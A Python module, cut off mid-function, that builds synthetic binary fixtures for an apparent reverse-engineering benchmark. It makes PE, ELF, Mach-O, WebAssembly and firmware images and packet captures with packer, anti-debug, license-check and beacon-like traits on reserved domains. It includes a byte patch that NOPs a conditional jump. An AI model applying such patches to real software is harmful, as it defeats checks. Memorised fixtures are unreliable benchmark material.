"""Deterministic synthetic binary fixtures (PE, ELF, Mach-O, Rust, firmware)."""

from __future__ import annotations

import base64
import hashlib
import json
import socket
import struct
import zlib

# Deterministic synthetic .NET PE branch stub (RVA 0x2080, file offset 0x280):
#   test rax, rax ; jz +0x0a ; mov eax, 1 ; ret
PE_BRANCH_RVA = 0x2080
PE_BRANCH_FILE_OFFSET = 0x280
PE_BRANCH_BYTES = bytes.fromhex("48 85 C0 74 0A B8 01 00 00 00 C3 90 90 90 90 90")
PE_PATCH_NOP_JZ = bytes.fromhex("90 90")
PE_BRANCH_PATCH_OFFSET = PE_BRANCH_FILE_OFFSET + 3  # `74 0A` -> `90 90`


def build_pe_dotnet_fixture() -> bytes:
    """Build a valid 64-bit .NET PE with CLR header, BSJB metadata, branch stub, and syscall stub."""
    pe_off = 0x80
    opt_size = 0xF0
    sec_table_off = pe_off + 4 + 20 + opt_size
    raw_text_off = 0x200
    text_rva = 0x2000
    text_size = 0x600
    image_base = 0x140000000

    buf = bytearray(raw_text_off + text_size)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, pe_off)
    buf[pe_off : pe_off + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, pe_off + 4, 0x8664, 1, 0, 0, 0, opt_size, 0x0022)

    opt = pe_off + 24
    struct.pack_into("<H", buf, opt, 0x20B)  # PE32+
    struct.pack_into("<Q", buf, opt + 24, image_base)
    struct.pack_into("<I", buf, opt + 32, 0x1000)
    struct.pack_into("<I", buf, opt + 36, 0x200)
    struct.pack_into("<I", buf, opt + 56, 0x3000)
    struct.pack_into("<I", buf, opt + 60, raw_text_off)
    struct.pack_into("<I", buf, opt + 108, 16)
    struct.pack_into("<II", buf, opt + 112 + 14 * 8, text_rva, 72)  # COM Descriptor

    buf[sec_table_off : sec_table_off + 5] = b".text"
    struct.pack_into(
        "<IIIIIIHHI",
        buf,
        sec_table_off + 8,
        text_size,
        text_rva,
        text_size,
        raw_text_off,
        0,
        0,
        0,
        0,
        0x60000020,
    )

    meta_rva = text_rva + 0x100
    meta_off = raw_text_off + 0x100
    struct.pack_into("<IHHIIIII", buf, raw_text_off, 72, 2, 5, meta_rva, 0xC0, 0x00000001, 0x06000001, 0)

    branch_off = raw_text_off + (PE_BRANCH_RVA - text_rva)
    buf[branch_off : branch_off + len(PE_BRANCH_BYTES)] = PE_BRANCH_BYTES

    ver = b"v4.0.30319\x00\x00"
    buf[meta_off : meta_off + 4] = b"BSJB"
    struct.pack_into("<HHII", buf, meta_off + 4, 1, 1, 0, len(ver))
    buf[meta_off + 16 : meta_off + 16 + len(ver)] = ver
    pos = meta_off + 16 + len(ver)
    struct.pack_into("<HH", buf, pos, 0, 2)
    pos += 4
    for stream_off, stream_size, stream_name in (
        (0x60, 0x20, b"#~\x00\x00"),
        (0x80, 0x20, b"#Strings\x00\x00\x00\x00"),
    ):
        struct.pack_into("<II", buf, pos, stream_off, stream_size)
        pos += 8
        buf[pos : pos + len(stream_name)] = stream_name
        pos += len(stream_name)

    marker_blob = (
        b"ReverseLabBenchManagedApp\x00"
        b"IsDebuggerPresent\x00GetTickCount64\x00VirtualProtect\x00"
        b"\x4c\x8b\xd1\xb8\x18\x00\x00\x00\x0f\x05\xc3"  # mov r10, rcx; mov eax, 0x18; syscall; ret
    )
    buf[raw_text_off + 0x280 : raw_text_off + 0x280 + len(marker_blob)] = marker_blob
    return bytes(buf)


def build_elf64_fixture(
    *,
    pie: bool = True,
    full_relro: bool = True,
    relro: bool = True,
    nx: bool = True,
    canary: bool = True,
    fortify: bool = True,
    stripped: bool = False,
    high_entropy_section: bool = False,
) -> bytes:
    """Build a minimal valid x86_64 ELF64 binary with configurable hardening & entropy."""
    phoff = 64
    phentsize = 56
    phnum = 5 if relro else 4
    interp_off = phoff + phnum * phentsize
    interp_bytes = b"/lib64/ld-linux-x86-64.so.2\x00"

    dynstr_off = interp_off + 64
    dynstr = b"\x00libc.so.6\x00__stack_chk_fail\x00system\x00__memcpy_chk\x00main\x00"
    off_libc = dynstr.index(b"libc.so.6")
    off_canary = dynstr.index(b"__stack_chk_fail")
    off_system = dynstr.index(b"system")
    off_fortify = dynstr.index(b"__memcpy_chk")
    off_main = dynstr.index(b"main")

    flags_1 = (0x1 if full_relro else 0) | (0x08000000 if pie else 0)
    dyn_entries = [
        (1, off_libc),  # DT_NEEDED
        (0x6FFFFFFB, flags_1),  # DT_FLAGS_1
        (0, 0),
    ]
    dyn_bytes = b"".join(struct.pack("<qQ", tag, val) for tag, val in dyn_entries)
    dyn_off = dynstr_off + 128

    syms = [
        (0, 0, 0, 0, 0, 0),
        (off_system, 0x12, 0, 0, 0, 0),
        (off_main, 0x12, 0, 1, 0x1000, 32),
    ]
    if canary:
        syms.insert(1, (off_canary, 0x12, 0, 0, 0, 0))
    if fortify:
        syms.insert(1, (off_fortify, 0x12, 0, 0, 0, 0))
    dynsym_bytes = b"".join(struct.pack("<IBBHQQ", *row) for row in syms)
    dynsym_off = dyn_off + 128

    shstr = b"\x00.text\x00.dynstr\x00.dynamic\x00.dynsym\x00.symtab\x00.enc\x00.shstrtab\x00"
    shstr_off = dynsym_off + 256
    text_off = shstr_off + 128
    text_bytes = b"\x90" * 64
    enc_off = text_off + 128
    # Deterministic high-entropy payload (~7.9 bits/byte across 2048 bytes, >= 1024B detector threshold)
    enc_bytes = b"".join(hashlib.sha256(f"bench-enc-{i}".encode("ascii")).digest() for i in range(64))
    shoff = enc_off + (len(enc_bytes) + 64 if high_entropy_section else 0)

    sec_specs: list[tuple[int, int, int, int, int, int, int, int, int, int]] = [
        (0, 0, 0, 0, 0, 0, 0, 0, 0, 0),
        (shstr.index(b".text"), 1, 6, 0x1000, text_off, len(text_bytes), 0, 0, 16, 0),
        (shstr.index(b".dynstr"), 3, 2, 0x2000, dynstr_off, len(dynstr), 0, 0, 1, 0),
        (shstr.index(b".dynamic"), 6, 3, 0x3000, dyn_off, len(dyn_bytes), 2, 0, 8, 16),
        (shstr.index(b".dynsym"), 11, 2, 0x4000, dynsym_off, len(dynsym_bytes), 2, 1, 8, 24),
    ]
    if not stripped:
        sec_specs.append((shstr.index(b".symtab"), 2, 0, 0, dynsym_off, len(dynsym_bytes), 2, 1, 8, 24))
    if high_entropy_section:
        sec_specs.append((shstr.index(b".enc"), 1, 2, 0x5000, enc_off, len(enc_bytes), 0, 0, 16, 0))
    shstr_idx = len(sec_specs)
    sec_specs.append((shstr.index(b".shstrtab"), 3, 0, 0, shstr_off, len(shstr), 0, 0, 1, 0))

    total_len = shoff + len(sec_specs) * 64
    buf = bytearray(total_len)
    buf[0:16] = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    struct.pack_into(
        "<HHIQQQIHHHHHH",
        buf,
        16,
        3 if pie else 2,  # ET_DYN or ET_EXEC
        62,  # EM_X86_64
        1,
        0x1000,
        phoff,
        shoff,
        0,
        64,
        phentsize,
        phnum,
        64,
        len(sec_specs),
        shstr_idx,
    )
    phdrs = [
        (1, 5, 0, 0, 0, total_len, total_len, 0x1000),  # PT_LOAD
        (2, 6, dyn_off, 0x3000, 0x3000, len(dyn_bytes), len(dyn_bytes), 8),  # PT_DYNAMIC
        (3, 4, interp_off, 0x200, 0x200, len(interp_bytes), len(interp_bytes), 1),  # PT_INTERP
        (0x6474E551, 6 if nx else 7, 0, 0, 0, 0, 0, 16),  # PT_GNU_STACK
    ]
    if relro:
        phdrs.append((0x6474E552, 4, dyn_off, 0x3000, 0x3000, len(dyn_bytes), len(dyn_bytes), 1))
    for i, ph in enumerate(phdrs):
        struct.pack_into("<IIQQQQQQ", buf, phoff + i * phentsize, *ph)

    buf[interp_off : interp_off + len(interp_bytes)] = interp_bytes
    buf[dynstr_off : dynstr_off + len(dynstr)] = dynstr
    buf[dyn_off : dyn_off + len(dyn_bytes)] = dyn_bytes
    buf[dynsym_off : dynsym_off + len(dynsym_bytes)] = dynsym_bytes
    buf[shstr_off : shstr_off + len(shstr)] = shstr
    buf[text_off : text_off + len(text_bytes)] = text_bytes
    if high_entropy_section:
        buf[enc_off : enc_off + len(enc_bytes)] = enc_bytes
    for i, sec in enumerate(sec_specs):
        struct.pack_into("<IIQQQQIIQQ", buf, shoff + i * 64, *sec)
    return bytes(buf)


def build_macho_arm64_fixture() -> bytes:
    """Build a valid 64-bit arm64 Mach-O with PIE, ObjC/Swift sections, FairPlay cryptid=1 & XML entitlements."""
    # Load command 1: LC_SEGMENT_64 (__TEXT with __objc_classname and __swift5_types)
    def _sect64(sectname: bytes, segname: bytes) -> bytes:
        return struct.pack(
            "<16s16sQQIIIIIIII",
            sectname.ljust(16, b"\x00")[:16],
            segname.ljust(16, b"\x00")[:16],
            0x100000000,
            0x100,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
        )

    lc_seg = (
        struct.pack(
            "<II16sQQQQIIII",
            0x19,  # LC_SEGMENT_64
            72 + 2 * 80,
            b"__TEXT".ljust(16, b"\x00"),
            0x100000000,
            0x4000,
            0,
            0x1000,
            5,
            5,
            2,
            0,
        )
        + _sect64(b"__objc_classname", b"__TEXT")
        + _sect64(b"__swift5_types", b"__TEXT")
    )

    def _lc_dylib(path: bytes) -> bytes:
        raw = path + b"\x00"
        pad = (8 - ((24 + len(raw)) % 8)) % 8
        cmdsize = 24 + len(raw) + pad
        return struct.pack("<IIIIII", 0xC, cmdsize, 24, 0, 0x00010000, 0x00010000) + raw + (b"\x00" * pad)

    lc_sys = _lc_dylib(b"/usr/lib/libSystem.B.dylib")
    lc_crypto = _lc_dylib(b"@rpath/libbench_crypto.dylib")
    lc_enc = struct.pack("<IIIIII", 0x2C, 24, 0x1000, 0x2000, 1, 0)  # LC_ENCRYPTION_INFO_64 cryptid=1

    ent_xml = (
        b'<?xml version="1.0" encoding="UTF-8"?>\n'
        b'<plist version="1.0"><dict>'
        b"<key>com.apple.security.get-task-allow</key><true/>"
        b"<key>application-identifier</key><string>BENCH.com.example.vault</string>"
        b"</dict></plist>\n"
    )
    ent_blob = struct.pack(">II", 0xFADE7171, 8 + len(ent_xml)) + ent_xml
    super_len = 12 + 8 + len(ent_blob)
    codesig_blob = struct.pack(">IIIII", 0xFADE0CC0, super_len, 1, 5, 20) + ent_blob

    lc_codesig_placeholder_len = 16
    cmds_size = len(lc_seg) + len(lc_sys) + len(lc_crypto) + len(lc_enc) + lc_codesig_placeholder_len
    cs_offset = 32 + cmds_size
    lc_codesig = struct.pack("<IIII", 0x1D, 16, cs_offset, len(codesig_blob))

    header = struct.pack(
        "<IIIIIIII",
        0xFEEDFACF,  # MH_MAGIC_64
        0x0100000C,  # CPU_TYPE_ARM64
        0,
        2,  # MH_EXECUTE
        5,  # ncmds
        cmds_size,
        0x00200000 | 0x01000000,  # MH_PIE | MH_NO_HEAP_EXECUTION
        0,
    )
    return header + lc_seg + lc_sys + lc_crypto + lc_enc + lc_codesig + codesig_blob


def build_rust_binary_fixture() -> bytes:
    """Build a synthetic ELF64 binary embedding deterministic rustc, Cargo crate & panic metadata."""
    base = build_elf64_fixture(pie=True, full_relro=True, relro=True, nx=True, canary=True, fortify=True, stripped=False)
    rust_blob = (
        b"\x00rustc 1.84.0 (9fc6b4312 2025-01-07)\x00"
        b"RUST_BACKTRACE\x00core::panicking::\x00rust_begin_unwind\x00"
        b"/rustc/9fc6b4312a871b235d9f48e5f9c6b4312a871b23/library/core/src/panicking.rs\x00"
        b"/cargo/registry/src/index.crates.io-6f17d22bba15001f/tokio-1.41.0/src/runtime/mod.rs\x00"
        b"/cargo/registry/src/index.crates.io-6f17d22bba15001f/ring-0.17.8/src/aead/aes_gcm.rs\x00"
        b"/cargo/registry/src/index.crates.io-6f17d22bba15001f/reqwest-0.12.9/src/client.rs\x00"
        b"src/vault_decrypt.rs\x00"
    )
    return base + rust_blob


def build_firmware_image_fixture() -> bytes:
    """Build a synthetic firmware image with U-Boot uImage, SquashFS, DTB, PEM, and encrypted partition."""
    buf = bytearray(0x5000)

    # 0x0000: U-Boot Legacy uImage (64-byte header)
    name = b"BenchRouterOS".ljust(32, b"\x00")
    struct.pack_into(
        ">IIIIIIIBBBB",
        buf,
        0x0000,
        0x27051956,  # magic
        0x11223344,  # hcrc
        1766400000,  # timestamp
        256,  # data size
        0x80008000,  # load addr
        0x80008000,  # entry addr
        0x55667788,  # dcrc
        5,  # Linux
        5,  # MIPS
        2,  # kernel
        0,  # none
    )
    buf[0x0020:0x0040] = name
    hint = b"BusyBox v1.36.1\x00console=ttyS0,115200\x00"
    buf[0x0040 : 0x0040 + len(hint)] = hint

    # 0x0200: SquashFS 4.0 LE superblock (compression=4 -> xz, block_size=131072)
    buf[0x0200:0x0204] = b"hsqs"
    struct.pack_into("<IIIHHHHHHH", buf, 0x0204, 42, 1766400000, 131072, 0, 4, 17, 0, 1, 4, 0)
    struct.pack_into("<Q", buf, 0x0228, 512)

    # 0x0400: Flattened Device Tree (DTB)
    struct.pack_into(">IIII", buf, 0x0400, 0xD00DFEED, 64, 40, 56)

    # 0x0500: PEM certificate header marker
    pem = b"-----BEGIN CERTIFICATE-----\nREVERSELAPBENCHCERT\n-----END CERTIFICATE-----\n"
    buf[0x0500 : 0x0500 + len(pem)] = pem

    # 0x3000: 8192 bytes of unexplained deterministic high-entropy encrypted partition (>4 KiB after SquashFS)
    enc_blob = b"".join(hashlib.sha256(f"fw-enc-block-{i}".encode("ascii")).digest() for i in range(256))
    buf[0x3000 : 0x3000 + len(enc_blob)] = enc_blob
    return bytes(buf)


def build_pe_rich_packed_fixture() -> bytes:
    """Build a synthetic PE32+ DLL exercising Rich, IAT/imphash, EAT, TLS, RSDS PDB, Authenticode, and overlay."""
    pe_off = 0xD0
    opt_size = 0xF0
    sec_table_off = pe_off + 4 + 20 + opt_size
    raw_text_off = 0x400
    text_rva = 0x1000
    text_size = 0x800
    raw_upx_off = raw_text_off + text_size
    upx_rva = 0x2000
    upx_size = 0x600
    image_base = 0x140000000

    overlay_blob = b"RLAB_OVERLAY_DATA" * 16
    cert_off = raw_upx_off + upx_size
    cert_blob = struct.pack("<IHH", 0x20, 0x0200, 0x0002) + (b"\xaa" * 0x18)
    total_size = cert_off + len(cert_blob) + len(overlay_blob)
    buf = bytearray(total_size)

    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, pe_off)

    # Rich header at [0x80, 0xA8)
    xor_key = 0x12345678
    clear_rich = b"DanS" + (b"\x00" * 12) + struct.pack("<IIII", (0x0104 << 16) | 30000, 5, (0x0093 << 16) | 29000, 1)
    for i in range(0, len(clear_rich), 4):
        word = struct.unpack_from("<I", clear_rich, i)[0] ^ xor_key
        struct.pack_into("<I", buf, 0x80 + i, word)
    buf[0x80 + len(clear_rich) : 0x80 + len(clear_rich) + 4] = b"Rich"
    struct.pack_into("<I", buf, 0x80 + len(clear_rich) + 4, xor_key)

    # NT + COFF headers (DLL + x86_64)
    buf[pe_off : pe_off + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, pe_off + 4, 0x8664, 2, 1700000000, 0, 0, opt_size, 0x2022)

    opt = pe_off + 24
    struct.pack_into("<H", buf, opt, 0x20B)
    struct.pack_into("<I", buf, opt + 16, upx_rva + 0x10)
    struct.pack_into("<Q", buf, opt + 24, image_base)
    struct.pack_into("<I", buf, opt + 32, 0x1000)
    struct.pack_into("<I", buf, opt + 36, 0x200)
    struct.pack_into("<I", buf, opt + 56, 0x3000)
    struct.pack_into("<I", buf, opt + 60, raw_text_off)
    struct.pack_into("<H", buf, opt + 68, 3)  # WINDOWS_CUI
    struct.pack_into("<H", buf, opt + 70, 0x4160)  # ASLR | HighEntropyVA | DEP | CFG
    struct.pack_into("<I", buf, opt + 108, 16)

    exp_rva = text_rva + 0x000
    exp_off = raw_text_off + 0x000
    imp_rva = text_rva + 0x100
    imp_off = raw_text_off + 0x100
    dbg_rva = text_rva + 0x300
    dbg_off = raw_text_off + 0x300
    tls_rva = text_rva + 0x400
    tls_off = raw_text_off + 0x400

    dd_base = opt + 112
    struct.pack_into("<II", buf, dd_base + 0 * 8, exp_rva, 0x80)
    struct.pack_into("<II", buf, dd_base + 1 * 8, imp_rva, 0x40)
    struct.pack_into("<II", buf, dd_base + 4 * 8, cert_off, len(cert_blob))
    struct.pack_into("<II", buf, dd_base + 6 * 8, dbg_rva, 28)
    struct.pack_into("<II", buf, dd_base + 9 * 8, tls_rva, 40)

    # Section 0: .text (RX)
    buf[sec_table_off : sec_table_off + 5] = b".text"
    struct.pack_into("<IIIIIIHHI", buf, sec_table_off + 8, text_size, text_rva, text_size, raw_text_off, 0, 0, 0, 0, 0x60000020)
    # Section 1: UPX0 (RWX + high entropy)
    s1 = sec_table_off + 40
    buf[s1 : s1 + 4] = b"UPX0"
    struct.pack_into("<IIIIIIHHI", buf, s1 + 8, upx_size, upx_rva, upx_size, raw_upx_off, 0, 0, 0, 0, 0xE0000020)

    # Export directory
    exp_dll_rva = exp_rva + 0x40
    exp_name_rva = exp_rva + 0x58
    exp_funcs_rva = exp_rva + 0x28
    exp_names_rva = exp_rva + 0x2C
    exp_ords_rva = exp_rva + 0x30
    struct.pack_into("<IIHHIIIIIII", buf, exp_off, 0, 0, 0, 0, exp_dll_rva, 1, 1, 1, exp_funcs_rva, exp_names_rva, exp_ords_rva)
    struct.pack_into("<I", buf, exp_off + 0x28, text_rva + 0x500)
    struct.pack_into("<I", buf, exp_off + 0x2C, exp_name_rva)
    struct.pack_into("<H", buf, exp_off + 0x30, 0)
    buf[exp_off + 0x40 : exp_off + 0x40 + 13] = b"bench_dll.dll"
    buf[exp_off + 0x58 : exp_off + 0x58 + 11] = b"RunCheckFn\x00"

    # Import directory (KERNEL32.dll -> IsDebuggerPresent, VirtualAlloc)
    dll_name_rva = imp_rva + 0x40
    ilt_rva = imp_rva + 0x60
    hn1_rva = imp_rva + 0x80
    hn2_rva = imp_rva + 0xA0
    struct.pack_into("<IIIII", buf, imp_off, ilt_rva, 0, 0, dll_name_rva, ilt_rva)
    buf[imp_off + 0x40 : imp_off + 0x40 + 13] = b"KERNEL32.dll\x00"
    struct.pack_into("<QQQ", buf, imp_off + 0x60, hn1_rva, hn2_rva, 0)
    buf[imp_off + 0x80 : imp_off + 0x80 + 20] = b"\x00\x00IsDebuggerPresent\x00"
    buf[imp_off + 0xA0 : imp_off + 0xA0 + 15] = b"\x00\x00VirtualAlloc\x00"

    # Debug directory (CodeView RSDS)
    rsds_off = dbg_off + 0x40
    rsds_rva = dbg_rva + 0x40
    rsds_blob = b"RSDS" + (b"\x11" * 16) + struct.pack("<I", 1) + b"C:\\build\\bench_dll.pdb\x00"
    buf[rsds_off : rsds_off + len(rsds_blob)] = rsds_blob
    struct.pack_into("<IIHHIIII", buf, dbg_off, 0, 0, 0, 0, 2, len(rsds_blob), rsds_rva, rsds_off)

    # TLS directory (64-bit) with 1 callback
    cb_table_rva = tls_rva + 0x40
    cb_table_off = tls_off + 0x40
    cb_va = image_base + text_rva + 0x520
    struct.pack_into("<QQQQII", buf, tls_off, 0, 0, 0, image_base + cb_table_rva, 0, 0)
    struct.pack_into("<QQ", buf, cb_table_off, cb_va, 0)

    # High-entropy deterministic UPX0 section
    enc_blob = b"".join(hashlib.sha256(f"bench-pe-upx-{i}".encode("ascii")).digest() for i in range(upx_size // 32))
    buf[raw_upx_off : raw_upx_off + len(enc_blob)] = enc_blob

    buf[cert_off : cert_off + len(cert_blob)] = cert_blob
    buf[cert_off + len(cert_blob) :] = overlay_blob
    return bytes(buf)


def build_wasm_module_fixture() -> bytes:
    """Build a synthetic WebAssembly v1 module with imports, exports, debug name, hints, and high-entropy payload."""

    def _uleb128(value: int) -> bytes:
        res = bytearray()
        while True:
            b = value & 0x7F
            value >>= 7
            res.append(b | 0x80 if value else b)
            if not value:
                return bytes(res)

    def _wname(text: str) -> bytes:
        raw = text.encode("utf-8")
        return _uleb128(len(raw)) + raw

    def _wsec(sec_id: int, payload: bytes) -> bytes:
        return bytes([sec_id]) + _uleb128(len(payload)) + payload

    out = bytearray(b"\x00asm\x01\x00\x00\x00")
    # Types: 0: (i32, i32) -> (i32), 1: () -> ()
    out += _wsec(
        1,
        _uleb128(2)
        + bytes([0x60]) + _uleb128(2) + b"\x7f\x7f" + _uleb128(1) + b"\x7f"
        + bytes([0x60]) + _uleb128(0) + _uleb128(0),
    )
    imp_items = (
        _wname("wasi_snapshot_preview1") + _wname("fd_write") + b"\x00" + _uleb128(0)
        + _wname("env") + _wname("_emscripten_memcpy_big") + b"\x00" + _uleb128(0)
    )
    out += _wsec(2, _uleb128(2) + imp_items)
    # Functions: func[2] verify_license (type 0), func[3] _init (type 1, valid start fn)
    out += _wsec(3, _uleb128(2) + _uleb128(0) + _uleb128(1))
    out += _wsec(5, _uleb128(1) + b"\x01" + _uleb128(2) + _uleb128(16))
    exp_items = _wname("verify_license") + b"\x00" + _uleb128(2) + _wname("memory") + b"\x02" + _uleb128(0)
    out += _wsec(7, _uleb128(2) + exp_items)
    out += _wsec(8, _uleb128(3))
    body_verify = b"\x00\x20\x00\x20\x01\x6a\x0b"
    body_init = b"\x00\x0b"
    out += _wsec(10, _uleb128(2) + _uleb128(len(body_verify)) + body_verify + _uleb128(len(body_init)) + body_init)
    seg = b"rustc 1.84.0 bench-wasm-ok"
    out += _wsec(11, _uleb128(1) + b"\x00\x41\x00\x0b" + _uleb128(len(seg)) + seg)
    # Valid custom "name" section: module-name subsection (id=0)
    mod_name_sub = _wname("demo")
    out += _wsec(0, _wname("name") + b"\x00" + _uleb128(len(mod_name_sub)) + mod_name_sub)
    enc = b"".join(hashlib.sha256(f"bench-wasm-enc-{i}".encode("ascii")).digest() for i in range(12))
    out += _wsec(0, _wname("enc_payload") + enc)
    return bytes(out)


def build_pcapng_capture_fixture() -> bytes:
    """Build a synthetic PCAPNG capture with RFC 5737 IPs and RFC 2606 .invalid domains."""

    def _eth_ip(src: str, dst: str, proto: int, l4: bytes) -> bytes:
        eth = b"\xaa\xbb\xcc\xdd\xee\xff\x11\x22\x33\x44\x55\x66\x08\x00"
        ip = struct.pack(
            "!BBHHHBBH4s4s",
            0x45,
            0,
            20 + len(l4),
            1,
            0,
            64,
            proto,
            0,
            socket.inet_aton(src),
            socket.inet_aton(dst),
        )
        return eth + ip + l4

    def _tcp(sp: int, dp: int, payload: bytes) -> bytes:
        return struct.pack("!HHIIBBHHH", sp, dp, 1, 1, 5 << 4, 0x18, 8192, 0, 0) + payload

    def _udp(sp: int, dp: int, payload: bytes) -> bytes:
        return struct.pack("!HHHH", sp, dp, 8 + len(payload), 0) + payload

    req = (
        b"GET /api/v1/auth HTTP/1.1\r\n"
        b"Host: portal.example.invalid\r\n"
        b"User-Agent: BenchProbe/1.0\r\n"
        b"Authorization: Basic ZGVtbzp0b2tlbg==\r\n\r\n"
    )
    resp = b'HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 11\r\n\r\n{"ok":true}'
    qname = b"".join(bytes([len(p)]) + p.encode("ascii") for p in "beacon.example.invalid".split(".")) + b"\x00"
    dns = struct.pack("!HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0) + qname + struct.pack("!HH", 1, 1)

    host = b"vault.example.invalid"
    sni_entry = b"\x00" + struct.pack("!H", len(host)) + host
    sni_ext = struct.pack("!HH", 0x0000, len(sni_entry) + 2) + struct.pack("!H", len(sni_entry)) + sni_entry
    ch_body = b"\x03\x03" + (b"\x22" * 32) + b"\x00" + struct.pack("!HH", 2, 0x1301) + b"\x01\x00" + struct.pack("!H", len(sni_ext)) + sni_ext
    hs = b"\x01" + len(ch_body).to_bytes(3, "big") + ch_body
    tls_rec = b"\x16\x03\x01" + struct.pack("!H", len(hs)) + hs

    frames = [
        _eth_ip("198.51.100.10", "203.0.113.20", 6, _tcp(52000, 80, req)),
        _eth_ip("203.0.113.20", "198.51.100.10", 6, _tcp(80, 52000, resp)),
        _eth_ip("198.51.100.10", "198.51.100.53", 17, _udp(53000, 53, dns)),
        _eth_ip("198.51.100.10", "203.0.113.44", 6, _tcp(54000, 443, tls_rec)),
    ]

    def _block(btype: int, body: bytes) -> bytes:
        pad = (-len(body)) % 4
        padded = body + (b"\x00" * pad)
        total = 12 + len(padded)
        return struct.pack("<II", btype, total) + padded + struct.pack("<I", total)

    shb = _block(0x0A0D0D0A, struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1))
    idb = _block(0x00000001, struct.pack("<HHI", 1, 0, 65535))
    epbs = b"".join(_block(0x00000006, struct.pack("<IIIII", 0, 0, i * 1000, len(f), len(f)) + f) for i, f in enumerate(frames))
    return shb + idb + epbs


def build_campaign_pcapng_fixture() -> bytes:
    """Build a synthetic PCAPNG sharing RFC 2606/5737 infrastructure with the campaign stager/LNK."""

    def _eth_ip(src: str, dst: str, proto: int, l4: bytes) -> bytes:
        eth = b"\xaa\xbb\xcc\xdd\xee\xff\x11\x22\x33\x44\x55\x66\x08\x00"
        ip = struct.pack(
            "!BBHHHBBH4s4s",
            0x45,
            0,
            20 + len(l4),
            1,
            0,
            64,
            proto,
            0,
            socket.inet_aton(src),
            socket.inet_aton(dst),
        )
        return eth + ip + l4

    def _tcp(sp: int, dp: int, payload: bytes) -> bytes:
        return struct.pack("!HHIIBBHHH", sp, dp, 1, 1, 5 << 4, 0x18, 8192, 0, 0) + payload

    def _udp(sp: int, dp: int, payload: bytes) -> bytes:
        return struct.pack("!HHHH", sp, dp, 8 + len(payload), 0) + payload

    req = (
        b"GET /health HTTP/1.1\r\n"
        b"Host: 198.51.100.88\r\n"
        b"User-Agent: CampaignProbe/1.0\r\n\r\n"
    )
    qname = b"".join(bytes([len(p)]) + p.encode("ascii") for p in "stage2.example.invalid".split(".")) + b"\x00"
    dns = struct.pack("!HHHHHH", 0x2233, 0x0100, 1, 0, 0, 0) + qname + struct.pack("!HH", 1, 1)

    frames = [
        _eth_ip("198.51.100.10", "198.51.100.88", 6, _tcp(52100, 80, req)),
        _eth_ip("198.51.100.10", "198.51.100.53", 17, _udp(53100, 53, dns)),
    ]

    def _block(btype: int, body: bytes) -> bytes:
        pad = (-len(body)) % 4
        padded = body + (b"\x00" * pad)
        total = 12 + len(padded)
        return struct.pack("<II", btype, total) + padded + struct.pack("<I", total)

    shb = _block(0x0A0D0D0A, struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1))
    idb = _block(0x00000001, struct.pack("<HHI", 1, 0, 65535))
    epbs = b"".join(_block(0x00000006, struct.pack("<IIIII", 0, 0, i * 1000, len(f), len(f)) + f) for i, f in enumerate(frames))
    return shb + idb + epbs


def build_sectionless_elf64_fixture() -> bytes:
    """Build a deterministic stripped ELF64 LE ET_DYN x86_64 binary with e_shnum=0 and PT_DYNAMIC."""
    dynstr = b"\x00libc.so.6\x00$ORIGIN\x00"
    strtab_off = 0x400
    dyn_off = 0x300
    dyn_entries = [
        (5, strtab_off),                  # DT_STRTAB (vaddr == fileoff under PT_LOAD)
        (10, len(dynstr)),                # DT_STRSZ
        (1, 1),                           # DT_NEEDED -> libc.so.6
        (29, 11),                         # DT_RUNPATH -> $ORIGIN
        (0x6FFFFFFB, 0x1 | 0x08000000),   # DT_FLAGS_1 -> DF_1_NOW | DF_1_PIE
        (0, 0),                           # DT_NULL
    ]
    dyn_bytes = b"".join(struct.pack("<qQ", t, v) for t, v in dyn_entries)

    buf = bytearray(0x600)
    buf[:16] = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    struct.pack_into(
        "<HHIQQQIHHHHHH",
        buf,
        16,
        3, 62, 1, 0, 64, 0, 0, 64, 56, 3, 64, 0, 0,
    )
    # PT_LOAD
    struct.pack_into("<IIQQQQQQ", buf, 64, 1, 5, 0, 0, 0, len(buf), len(buf), 0x1000)
    # PT_DYNAMIC
    struct.pack_into("<IIQQQQQQ", buf, 64 + 56, 2, 6, dyn_off, dyn_off, dyn_off, len(dyn_bytes), len(dyn_bytes), 8)
    # PT_GNU_RELRO
    struct.pack_into("<IIQQQQQQ", buf, 64 + 112, 0x6474E552, 4, dyn_off, dyn_off, dyn_off, len(dyn_bytes), len(dyn_bytes), 1)
    buf[dyn_off : dyn_off + len(dyn_bytes)] = dyn_bytes
    buf[strtab_off : strtab_off + len(dynstr)] = dynstr
    return bytes(buf)


def build_pe_delay_nb10_fixture() -> bytes:
    """Build a synthetic PE32+ executable with empty IAT, 2 delay-load DLLs, and legacy NB10 PDB."""
    buf = bytearray(0x800)
    pe_off = 0x80
    opt_size = 0xF0
    sec_off = pe_off + 24 + opt_size
    buf[:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, pe_off)
    buf[pe_off : pe_off + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, pe_off + 4, 0x8664, 1, 0, 0, 0, opt_size, 0x0022)
    opt = pe_off + 24
    struct.pack_into("<H", buf, opt, 0x20B)
    struct.pack_into("<Q", buf, opt + 24, 0x140000000)
    struct.pack_into("<I", buf, opt + 56, 0x2000)
    struct.pack_into("<I", buf, opt + 60, 0x400)
    struct.pack_into("<I", buf, opt + 108, 16)

    # DataDirectory[6] Debug (NB10 CodeView) & DataDirectory[13] Delay Import
    dbg_rva = 0x1000
    delay_rva = 0x1060
    struct.pack_into("<II", buf, opt + 112 + 6 * 8, dbg_rva, 28)
    struct.pack_into("<II", buf, opt + 112 + 13 * 8, delay_rva, 96)

    # .rdata section mapping RVA 0x1000 -> raw 0x400 (size 0x400)
    buf[sec_off : sec_off + 8] = b".rdata\x00\x00"
    struct.pack_into("<IIIIIIHHI", buf, sec_off + 8, 0x400, 0x1000, 0x400, 0x400, 0, 0, 0, 0, 0x40000040)

    # Debug directory at raw 0x400 pointing to NB10 record at raw 0x420
    nb10_raw = 0x420
